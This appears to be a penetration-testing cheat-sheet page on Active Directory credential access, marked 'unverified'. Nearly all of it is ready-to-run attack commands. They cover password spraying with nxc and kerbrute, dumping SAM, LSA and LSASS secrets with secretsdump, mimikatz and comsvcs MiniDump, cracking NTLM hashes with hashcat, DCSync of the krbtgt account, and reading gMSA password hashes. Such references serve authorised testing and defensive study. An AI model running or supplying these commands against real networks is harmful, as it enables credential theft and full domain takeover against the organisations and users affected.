---
title: Credential access
description: Password spraying, dumping and cracking credential material, DCSync, and readable gMSA passwords.
status: unverified
origin: privilege-escalation/active-directory-privesc.md §5–6, §8, §16
related:
  - active-directory/pass-the-hash
  - post-exploitation/credential-looting
sources:
  - impacket
---

## Password spraying (careful with lockout policy)

```bash
nxc smb DC_IP -u users.txt -p 'Season2025!' --continue-on-success
nxc smb DC_IP -u users.txt -p passwords.txt --no-bruteforce   # 1:1 user:pass
kerbrute passwordspray -d DOMAIN --dc DC_IP users.txt 'Welcome1'
# Check policy first:  nxc smb DC_IP -u USER -p PASS --pass-pol
```

## Credential material: dumping & cracking

```bash
# Remote SAM / LSA / cached (local admin needed on target)
impacket-secretsdump DOMAIN/USER:PASS@TARGET_IP
nxc smb TARGET_IP -u USER -p PASS --sam --lsa --dpapi
# LSASS dump (Windows, then parse offline)
C:\> mimikatz "privilege::debug" "sekurlsa::logonpasswords" exit
C:\> rundll32 comsvcs.dll MiniDump <lsass_pid> C:\lsass.dmp full   # procdump alt
attacker$ pypykatz lsa minidump lsass.dmp
# Crack NTLM
hashcat -m 1000 ntlm.txt rockyou.txt
```

## DCSync (replicate secrets — needs Replicating-Directory-Changes rights)

```bash
# Requires DS-Replication-Get-Changes(-All) — DA, or a delegated/ACL-granted account
impacket-secretsdump DOMAIN/USER:PASS@DC_IP -just-dc
impacket-secretsdump DOMAIN/USER:PASS@DC_IP -just-dc-user DOMAIN/krbtgt
# Windows
C:\> mimikatz "lsadump::dcsync /domain:DOMAIN /user:krbtgt" exit
```

## gMSA & readable passwords

```bash
# Group Managed Service Accounts you can read
nxc ldap DC_IP -u USER -p PASS --gmsa
python3 gMSADumper.py -u USER -p PASS -d DOMAIN
# -> NT hash of the gMSA -> PtH / silver ticket
```
